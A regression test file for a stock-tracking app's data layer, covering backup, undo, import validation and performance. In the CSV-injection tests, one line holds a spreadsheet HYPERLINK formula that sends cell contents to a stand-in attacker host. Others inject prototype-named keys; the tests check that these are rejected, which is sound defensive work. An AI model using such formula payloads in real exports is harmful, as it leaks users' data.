// SPDX-License-Identifier: GPL-3.0-only
// Regression tests for the data findings of the final review of rc1 (docs/review/final-review-rc1.md),
// against the real data layer, the backup service and the import service: M2, M3, m1–m6.
import fc from 'fast-check';
import { beforeAll, beforeEach, describe, expect, it } from 'vitest';
import { buildExportFile } from '../../../src/data/dump';
import {
  addStock,
  deleteAllData,
  removeBatch,
  undo,
  useStock as takeStock,
} from '../../../src/data/operations';
import { categoriesRepository, locationsRepository, productsRepository } from '../../../src/data/repositories';
import type { ExportFileV1, Product } from '../../../src/domain/types';
import { initI18n } from '../../../src/i18n';
import { createFakeSnapshotFiles } from '../../../src/services/backup/files.fake';
import { createBackupService } from '../../../src/services/backup/snapshot';
import { parseBackupFile } from '../../../src/services/backup/validateFile';
import { createExportImportService } from '../../../src/services/exportImport/service';
import type { ExportImportService } from '../../../src/services/exportImport/types';
import { parseJsonBackup } from '../../../src/services/exportImport/validate';
import { type Harness, loadSample, sampleData, setupData } from '../../../src/test/dataHarness';

let h: Harness;
let service: ExportImportService;
beforeAll(() => initI18n('en'));
beforeEach(async () => {
  h = await setupData();
  await loadSample();
  service = createExportImportService({ clock: h.clock, appVersion: '1.0.0', suspendBackup: (fn) => fn() });
});

const envelope = (data: ExportFileV1['data']): ExportFileV1 => ({
  format: 'myprepstock-backup',
  formatVersion: 1,
  schemaVersion: 4,
  appVersion: '1.0.0',
  kind: 'export',
  exportedAt: '2026-11-24T09:00:00.000Z',
  deviceId: 'dev-x',
  counts: Object.fromEntries(Object.entries(data).map(([k, v]) => [k, v.length])) as ExportFileV1['counts'],
  data,
});

/** The snapshot and the JSON export of the current database both validate. */
async function restorable(): Promise<{ snapshot: string | true; exported: string | true }> {
  const { file } = await buildExportFile('snapshot', '1.0.0');
  const a = parseBackupFile(JSON.stringify(file));
  const b = parseJsonBackup(JSON.stringify({ ...file, kind: 'export' }));
  return { snapshot: a.ok ? true : a.error, exported: b.ok ? true : JSON.stringify(b) };
}

const liveTotal = async (productId: string) =>
  (await h.db.batches.where('productId').equals(productId).toArray())
    .filter((b) => b.deletedAt === null)
    .reduce((s, b) => s + b.quantity, 0);

describe('M2: Keep newest does not bring back stock used up after the backup', () => {
  it('a batch used up three days after the export stays used up', async () => {
    const { text } = await service.exportJson();
    const batch = (await h.db.batches.toArray()).find((b) => b.deletedAt === null)!;
    h.clock.advance(3 * 24 * 3600 * 1000);
    await removeBatch(batch.id, 'use');
    const total = await liveTotal(batch.productId);
    h.clock.advance(3600 * 1000);
    const r = await service.preview({ name: 'old.json', text });
    if (!r.ok) throw new Error(r.error);
    await service.apply(r.token, 'keepNewest');
    expect((await h.db.batches.get(batch.id))?.deletedAt).not.toBeNull();
    expect(await liveTotal(batch.productId)).toBe(total);
  });

  it('a product deleted after the export stays deleted, and the preview does not call it New', async () => {
    const { text } = await service.exportJson();
    const p = (await h.db.products.toArray()).find((x) => x.deletedAt === null)!;
    h.clock.advance(24 * 3600 * 1000);
    await productsRepository.remove(p.id);
    const r = await service.preview({ name: 'old.json', text });
    if (!r.ok) throw new Error(r.error);
    expect(r.preview.added.map((a) => a.name)).not.toContain(p.name);
    expect(r.preview.conflicts.map((c) => c.name)).toContain(p.name);
    await service.apply(r.token, 'keepNewest');
    expect((await h.db.products.get(p.id))?.deletedAt).not.toBeNull();
  });
});

describe('M3: tombstones never make a snapshot or an export unreadable', () => {
  it('a deleted product whose barcode is scanned again: snapshot, export and restore all work', async () => {
    const p = (await h.db.products.toArray()).find((x) => x.barcode !== null && x.deletedAt === null)!;
    await productsRepository.remove(p.id);
    await addStock({
      kind: 'online',
      barcode: p.barcode,
      name: p.name,
      categoryId: p.categoryId,
      expiry: { type: 'none' },
      quantity: 1,
      locationId: 'loc_pantry',
    });
    expect(await restorable()).toEqual({ snapshot: true, exported: true });

    const files = createFakeSnapshotFiles(() => h.clock.now());
    const backup = createBackupService({ files, clock: h.clock, appVersion: '1.0.0', subscribe: () => () => undefined });
    await backup.flush();
    await deleteAllData({ language: 'en' }); // stands in for an evicted database
    expect(await backup.findRestorable()).toMatchObject({ file: 'latest.json' });
  });

  it('a deleted category or location whose name is used again keeps the files valid', async () => {
    const cat = await categoriesRepository.create('Hygiene');
    await categoriesRepository.remove(cat.id);
    await categoriesRepository.create('Hygiene');
    const loc = await locationsRepository.create('Cellar');
    await locationsRepository.remove(loc.id);
    await locationsRepository.create('Cellar');
    expect(await restorable()).toEqual({ snapshot: true, exported: true });
  });

  it('property: after any sequence of operations the snapshot and the export validate', async () => {
    const op = fc.oneof(
      fc.record({ t: fc.constant('add' as const), code: fc.integer({ min: 0, max: 3 }), q: fc.integer({ min: 1, max: 5 }) }),
      fc.record({ t: fc.constant('use' as const), i: fc.nat(), q: fc.integer({ min: 1, max: 4 }) }),
      fc.record({ t: fc.constant('remove' as const), i: fc.nat() }),
      fc.record({ t: fc.constant('deleteProduct' as const), i: fc.nat() }),
      fc.record({ t: fc.constant('undo' as const) }),
      fc.record({ t: fc.constant('location' as const), i: fc.nat() }),
    );
    await fc.assert(
      fc.asyncProperty(fc.array(op, { minLength: 1, maxLength: 12 }), async (ops) => {
        h = await setupData();
        await loadSample();
        let lastGroup: string | null = null;
        const live = async () => (await h.db.products.toArray()).filter((p) => p.deletedAt === null);
        for (const o of ops) {
          h.clock.advance(1000);
          try {
            if (o.t === 'add') {
              const r = await addStock({
                kind: 'online',
                barcode: `560123456789${o.code}`,
                name: `Thing ${o.code}`,
                categoryId: 'cat_food',
                expiry: { type: 'none' },
                quantity: o.q,
                locationId: 'loc_pantry',
              });
              lastGroup = r.groupId;
            } else if (o.t === 'use' || o.t === 'deleteProduct') {
              const list = await live();
              const p = list[o.i % list.length] as Product | undefined;
              if (!p) continue;
              if (o.t === 'use') lastGroup = await takeStock(p.id, o.q);
              else await productsRepository.remove(p.id);
            } else if (o.t === 'remove') {
              const list = (await h.db.batches.toArray()).filter((b) => b.deletedAt === null);
              const b = list[o.i % list.length];
              if (b) lastGroup = await removeBatch(b.id, 'discard');
            } else if (o.t === 'undo') {
              if (lastGroup) await undo(lastGroup);
            } else {
              const l = await locationsRepository.create(`Shelf ${o.i % 3}`);
              await locationsRepository.remove(l.id);
            }
          } catch {
            /* a refused operation (not enough stock, name taken…) changes nothing */
          }
        }
        expect(await restorable()).toEqual({ snapshot: true, exported: true });
      }),
      { numRuns: 25 },
    );
  }, 120_000);
});

describe('m1: the import schema knows only its own properties', () => {
  it('keys named like Object.prototype members are rejected like any unknown key', async () => {
    const file = JSON.parse((await service.exportJson()).text) as ExportFileV1;
    for (const key of ['constructor', 'toString', 'hasOwnProperty', '__proto__']) {
      const text = JSON.stringify(file).replace('"needsDetails":', `"${key}":{"x":1},"needsDetails":`);
      const parsed = parseJsonBackup(text);
      expect(parsed.ok, key).toBe(false);
    }
  });
});

describe('m2: ids are plain, and no CSV cell can run as a formula', () => {
  it('an id that is not letters, digits, _ or - is rejected', async () => {
    const data = sampleData();
    (data.products[0] as Product).id = '=HYPERLINK("http://evil.example/?"&A2,"x")';
    const parsed = parseJsonBackup(JSON.stringify(envelope(data)));
    expect(parsed).toMatchObject({ ok: false, error: 'invalid', detail: { table: 'products', field: 'id' } });
  });

  it('every CSV cell that starts with a trigger character is guarded, tabs and carriage returns too', async () => {
    const p = (await h.db.products.toArray()).find((x) => x.deletedAt === null)!;
    await h.db.products.put({ ...p, name: '\tcmd', notes: '\r=1+1', brand: '@SUM(1)' });
    const csv = (await service.exportCsv()).text;
    const line = csv.split('\r\n').find((l) => l.includes('cmd'))!;
    expect(line).toContain("'\tcmd");
    expect(line).toContain("'@SUM(1)");
    expect(line).toMatch(/"'\r=1\+1"/);
  });
});

describe('m3: restore enforces the invariants of the write path', () => {
  beforeEach(async () => {
    await deleteAllData({ language: 'en' });
  });
  const preview = (mutate: (d: ExportFileV1['data']) => void) => {
    const d = sampleData();
    mutate(d);
    return service.preview({ name: 'x.json', text: JSON.stringify(envelope(d)) });
  };
  const deleted = '2026-11-01T00:00:00.000Z';

  it.each<[string, (d: ExportFileV1['data']) => void]>([
    ['a live batch of a deleted product', (d) => {
      const b = d.batches.find((x) => x.deletedAt === null)!;
      d.products.find((p) => p.id === b.productId)!.deletedAt = deleted;
    }],
    ['a live batch in a deleted location', (d) => {
      const loc = d.batches.find((x) => x.deletedAt === null)!.locationId;
      d.locations.find((l) => l.id === loc)!.deletedAt = deleted;
    }],
    ['two kit reviews in progress', (d) => {
      const k = { id: 'k1', createdAt: deleted, updatedAt: deleted, deletedAt: null, startedOn: '2026-11-01', completedOn: null, checkIds: ['a'], done: {}, note: null };
      d.kitReviews.push(k as never, { ...k, id: 'k2' } as never);
    }],
    ['two live locations with the same name', (d) => {
      const named = { ...d.locations[0]!, nameKey: null, name: 'Cellar' };
      d.locations.push({ ...named, id: 'loc_dup1' }, { ...named, id: 'loc_dup2', name: 'cellar' });
    }],
  ])('rejects %s', async (_name, mutate) => {
    expect(await preview(mutate)).toMatchObject({ ok: false, error: 'invalid' });
  });

  it('repairs what can be repaired: a missing usual place, last-used location and orphan event', async () => {
    const r = await preview((d) => {
      d.products[0]!.usualLocationId = 'nope';
      d.settings[0]!.lastUsedLocationId = 'nope';
      d.stockEvents.push({ id: 'e1', createdAt: deleted, updatedAt: deleted, deletedAt: null, groupId: 'g', productId: 'ghost', batchId: 'ghost', type: 'use', quantityDelta: -1, quantityBefore: 1, locationId: 'ghost', expiryDate: null, filledOn: null, previousFilledOn: null, previousLocationId: null, previousExpiryDate: null, previousExpiryPrecision: null, occurredAt: deleted } as never);
    });
    if (!r.ok) throw new Error(r.error);
    await service.apply(r.token, 'keepNewest');
    const first = sampleData().products[0]!;
    expect((await h.db.products.get(first.id))?.usualLocationId).toBeNull();
    expect((await h.db.settings.toArray())[0]?.lastUsedLocationId).toBeNull();
    expect(await h.db.stockEvents.get('e1')).toBeUndefined();
  });

  it('a deleted product sharing a barcode with a live one is accepted (M3)', async () => {
    const r = await preview((d) => {
      const p = d.products.find((x) => x.barcode !== null)!;
      d.products.push({ ...p, id: 'p_old', deletedAt: deleted });
    });
    expect(r.ok).toBe(true);
  });
});

describe('m4 and m5: undo', () => {
  it('after Keep both, a later use can still be undone', async () => {
    const file = JSON.parse((await service.exportJson()).text) as ExportFileV1;
    const batch = file.data.batches.find((b) => b.deletedAt === null && b.quantity > 2)!;
    batch.quantity += 5;
    batch.updatedAt = '2026-11-25T00:00:00.000Z';
    const r = await service.preview({ name: 'x.json', text: JSON.stringify(file) });
    if (!r.ok) throw new Error(r.error);
    await service.apply(r.token, 'keepBoth');
    h.clock.advance(1000);
    const before = await liveTotal(batch.productId);
    const g = await takeStock(batch.productId, 1);
    expect(await undo(g)).toEqual({ ok: true });
    expect(await liveTotal(batch.productId)).toBe(before);
  });

  it('a clock that steps back does not let an undo erase a later use', async () => {
    const batch = (await h.db.batches.toArray()).filter((b) => b.deletedAt === null).sort((a, b) => b.quantity - a.quantity)[0]!;
    const before = await liveTotal(batch.productId);
    const real = h.clock.now.bind(h.clock);
    h.clock.now = () => {
      h.clock.advance(2);
      return real();
    };
    h.clock.advance(60_000);
    const g1 = await takeStock(batch.productId, 1);
    h.clock.advance(-30_000);
    await takeStock(batch.productId, 1);
    const u = await undo(g1);
    expect(u).toEqual({ ok: false, reason: 'changed' });
    expect(await liveTotal(batch.productId)).toBe(before - 2);
  });
});

describe('m6: a large import stays responsive', () => {
  it('15,000 products: validated and previewed in linear time, yielding to the UI in between', async () => {
    const d = sampleData();
    const p0 = d.products.find((x) => x.kind === 'standard' && x.barcode !== null)!;
    const b0 = d.batches.find((x) => x.productId === p0.id) ?? d.batches[0]!;
    for (let i = 0; i < 15_000; i += 1) {
      d.products.push({ ...p0, id: `big-p-${i}`, barcode: String(10000000000 + i), name: `Thing ${i}` });
      d.batches.push({ ...b0, id: `big-b-${i}`, productId: `big-p-${i}`, expiryDate: null, expiryPrecision: 'none', filledOn: null });
    }
    const text = JSON.stringify(envelope(d));
    expect(text.length).toBeGreaterThan(10_000_000);

    let t = performance.now();
    expect(parseJsonBackup(text).ok).toBe(true);
    const validateMs = performance.now() - t;

    let ticked = false;
    setTimeout(() => {
      ticked = true;
    }, 0);
    t = performance.now();
    const r = await service.preview({ name: 'big.json', text });
    const previewMs = performance.now() - t;
    expect(r.ok).toBe(true);
    // The UI got a turn while the preview ran (a timer queued before it fired before it finished).
    expect(ticked).toBe(true);
    // Before the fix: 3.6 s and 5.5 s on a desktop CPU (quadratic). Generous bounds for slow CI.
    expect(validateMs).toBeLessThan(3000);
    expect(previewMs).toBeLessThan(6000);
  }, 120_000);
});
